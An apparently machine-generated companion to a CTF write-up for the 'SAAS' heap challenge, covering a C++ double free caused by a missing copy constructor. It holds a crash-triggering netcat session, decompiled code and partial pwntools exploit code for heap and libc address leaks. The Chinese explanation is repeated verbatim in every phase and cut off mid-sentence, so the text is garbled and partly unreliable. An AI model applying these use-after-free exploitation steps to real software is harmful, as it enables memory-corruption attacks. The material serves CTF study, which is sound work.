# SAAS

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E9B3B0286201F7D6`
> Repository: maple3142/My-CTF-Challenges
> Original path: AIS3 Pre-exam 2022/SAAS/README.md
> Source: https://github.com/maple3142/My-CTF-Challenges/blob/7b3e786a2c20812f4da23536c7817bdfe8113dd6/AIS3%20Pre-exam%202022/SAAS/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `heap_exploitation`
**Platform:** AIS 3 Pre Exam 2022
**Difficulty:** 

## Description

This challenge is not about Software as a Service, but String as a Service.

## Concept

This challenge is not about Software as a Service, but String as a Service.

## Objective

Reproduce the documented solution for SAAS and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Crash
- Crash (command 2)
- Crash (command 3)
- Shell

## Tools

netcat, python, gdb

## Phases

### analysis: Crash

這個其實人工亂試就能弄出來了，看 pre-exam 的 Crash 版解題人數就知道: 基本上只要建立一個 String，然後重複 print 它兩次就能出現 double free。雖然很多人解掉，不過還是得理解這是什麼原因才能利用這個 bug 去 heap pwn。 選項三基本上就很單純的 print(*strs[idx])，而 print 函數也相當單純: 因為這題真正出問題的地方在於 class String 定義的時候沒有遵守 Rule of Three，尤其是沒有 copy constructor 這項導致了 double free。當 C++ 在把 *strs[idx] 傳遞給 print 的時候是直接 pass by value 的，所以整個 object 包括裡面的 pointer 都會被 copy。但是等函數 return 回來之後這個 copy 出來的物件就沒有存在的必要了，所以 ~String() 會被呼叫到。但是 copy 的時候預設是直接 shallow copy，pointer 也是原封不動的被 copy 了過去，所以第一次 ~String() 就會在原本

```bash
nc chals1.ais3.org 6008
===== S(tring)AAS =====
1. Create string
2. Edit string
3. Print string
4. Delete string
1
Index: 0
Content: peko
===== S(tring)AAS =====
1. Create string
2. Edit string
3. Print string
4. Delete string
3
Index: 0
Length: 4
Content: peko
===== S(tring)AAS =====
1. Create string
2. Edit string
3. Print string
4. Delete string
3
Index: 0
Length: 4
Content:
free(): double free detected in tcache 2
timeout: the monitored command dumped core
Aborted
<REDACTED_FLAG>
```

**Expected:** return 回來之後這個 copy 出來的物件就沒有存在的必要了，所以 ~String() 會被呼叫到。但是 copy 的時候預設是直接 shallow copy，pointer 也是原封不動的被 copy 了過去，所以第一次 ~String() 就會在原本的 string 中產生 dangling pointer，下次 print 的時候就 double free 了。 這種問題 Google 一下也是有很多的結果: https://www.

### analysis: Crash (command 2)

這個其實人工亂試就能弄出來了，看 pre-exam 的 Crash 版解題人數就知道: 基本上只要建立一個 String，然後重複 print 它兩次就能出現 double free。雖然很多人解掉，不過還是得理解這是什麼原因才能利用這個 bug 去 heap pwn。 選項三基本上就很單純的 print(*strs[idx])，而 print 函數也相當單純: 因為這題真正出問題的地方在於 class String 定義的時候沒有遵守 Rule of Three，尤其是沒有 copy constructor 這項導致了 double free。當 C++ 在把 *strs[idx] 傳遞給 print 的時候是直接 pass by value 的，所以整個 object 包括裡面的 pointer 都會被 copy。但是等函數 return 回來之後這個 copy 出來的物件就沒有存在的必要了，所以 ~String() 會被呼叫到。但是 copy 的時候預設是直接 shallow copy，pointer 也是原封不動的被 copy 了過去，所以第一次 ~String() 就會在原本

Documented artifact:
void print(String s) {
	printf("Length: %zu\n", s.len);
	printf("Content: ");
	write(1, s.str, s.len);
	printf("\n");
}

**Expected:** return 回來之後這個 copy 出來的物件就沒有存在的必要了，所以 ~String() 會被呼叫到。但是 copy 的時候預設是直接 shallow copy，pointer 也是原封不動的被 copy 了過去，所以第一次 ~String() 就會在原本的 string 中產生 dangling pointer，下次 print 的時候就 double free 了。 這種問題 Google 一下也是有很多的結果: https://www.

### analysis: Crash (command 3)

這個其實人工亂試就能弄出來了，看 pre-exam 的 Crash 版解題人數就知道: 基本上只要建立一個 String，然後重複 print 它兩次就能出現 double free。雖然很多人解掉，不過還是得理解這是什麼原因才能利用這個 bug 去 heap pwn。 選項三基本上就很單純的 print(*strs[idx])，而 print 函數也相當單純: 因為這題真正出問題的地方在於 class String 定義的時候沒有遵守 Rule of Three，尤其是沒有 copy constructor 這項導致了 double free。當 C++ 在把 *strs[idx] 傳遞給 print 的時候是直接 pass by value 的，所以整個 object 包括裡面的 pointer 都會被 copy。但是等函數 return 回來之後這個 copy 出來的物件就沒有存在的必要了，所以 ~String() 會被呼叫到。但是 copy 的時候預設是直接 shallow copy，pointer 也是原封不動的被 copy 了過去，所以第一次 ~String() 就會在原本

Documented artifact:
case 3:
        v11 = readidx();
        if ( !strs[v11] )
          goto LABEL_19;
        v4 = (__int64 *)strs[v11];
        v5 = v4[1];
        v10[0] = *v4;
        v10[1] = v5;
        print(v10);
        String::~String((String *)v10);
        break;

**Expected:** return 回來之後這個 copy 出來的物件就沒有存在的必要了，所以 ~String() 會被呼叫到。但是 copy 的時候預設是直接 shallow copy，pointer 也是原封不動的被 copy 了過去，所以第一次 ~String() 就會在原本的 string 中產生 dangling pointer，下次 print 的時候就 double free 了。 這種問題 Google 一下也是有很多的結果: https://www.

### exploitation: Shell

所以現在我們知道選項 3 的 print 實際上是 print + free，所以就有個 UAF 可以利用。 我的作法是先 leak 個 heap address 出來: 這樣第一次 printstr(0) 時把 aaaa... free 掉，然後 create 的時候因為大小相同從 tcache bin 拿出來當作 strs[1] 的 chunk，所以就有 strs[0]->str == strs[1]，然後因為 strs[1] 的最前面是放指向 bbbb... 的 pointer，再次 printstr(0) 就能 leak heap，之後可以方便計算一些其他 chunk 的 offset。 之後是要 leak libc，所以我先在前面部分的的前面加了這些東西: 這樣就能在 heap 上有個 unsorted bin，上面又會出現 libc 讓你 read。結合前面 leak 的 heap address 在 gdb debug 之後知道 libc 的位置是在上面 +0x60 的地方，所以可以寫出: edit 部分的概念和前面一樣是利用 strs[0]->str == strs[1

```python
def create(idx, val):
    io.sendlineafter(b"> ", b"1")
    io.sendlineafter(b"Index: ", str(idx).encode())
    io.sendlineafter(b"Content: ", val)

def edit(idx, val):
    io.sendlineafter(b"> ", b"2")
    io.sendlineafter(b"Index: ", str(idx).encode())
    io.sendlineafter(b"New Content: ", val)

def printstr(idx):
    io.sendlineafter(b"> ", b"3")
    io.sendlineafter(b"Index: ", str(idx).encode())

def delete(idx):
    io.sendlineafter(b"> ", b"4")
    io.sendlineafter(b"Index: ", str(idx).encode())
```

### exploitation: Shell (command 2)

所以現在我們知道選項 3 的 print 實際上是 print + free，所以就有個 UAF 可以利用。 我的作法是先 leak 個 heap address 出來: 這樣第一次 printstr(0) 時把 aaaa... free 掉，然後 create 的時候因為大小相同從 tcache bin 拿出來當作 strs[1] 的 chunk，所以就有 strs[0]->str == strs[1]，然後因為 strs[1] 的最前面是放指向 bbbb... 的 pointer，再次 printstr(0) 就能 leak heap，之後可以方便計算一些其他 chunk 的 offset。 之後是要 leak libc，所以我先在前面部分的的前面加了這些東西: 這樣就能在 heap 上有個 unsorted bin，上面又會出現 libc 讓你 read。結合前面 leak 的 heap address 在 gdb debug 之後知道 libc 的位置是在上面 +0x60 的地方，所以可以寫出: edit 部分的概念和前面一樣是利用 strs[0]->str == strs[1

```python
create(0, b"a" * 16)
printstr(0)
create(1, b"b" * 16)
printstr(0)
io.recvuntil(b"Content: ")
heap_addr = int.from_bytes(io.recvn(6), "little")
print(f"{heap_addr = :#x}")
```

### exploitation: Shell (command 3)

所以現在我們知道選項 3 的 print 實際上是 print + free，所以就有個 UAF 可以利用。 我的作法是先 leak 個 heap address 出來: 這樣第一次 printstr(0) 時把 aaaa... free 掉，然後 create 的時候因為大小相同從 tcache bin 拿出來當作 strs[1] 的 chunk，所以就有 strs[0]->str == strs[1]，然後因為 strs[1] 的最前面是放指向 bbbb... 的 pointer，再次 printstr(0) 就能 leak heap，之後可以方便計算一些其他 chunk 的 offset。 之後是要 leak libc，所以我先在前面部分的的前面加了這些東西: 這樣就能在 heap 上有個 unsorted bin，上面又會出現 libc 讓你 read。結合前面 leak 的 heap address 在 gdb debug 之後知道 libc 的位置是在上面 +0x60 的地方，所以可以寫出: edit 部分的概念和前面一樣是利用 strs[0]->str == strs[1

```python
create(15, b"a" * 0x500)
create(14, b"yyyy")  # no consolidate
printstr(15)
```

## Source

- Repository: `maple3142/My-CTF-Challenges`
- Path: `AIS3 Pre-exam 2022/SAAS/README.md`
- Commit: `7b3e786a2c20812f4da23536c7817bdfe8113dd6`
- URL: https://github.com/maple3142/My-CTF-Challenges/blob/7b3e786a2c20812f4da23536c7817bdfe8113dd6/AIS3%20Pre-exam%202022/SAAS/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
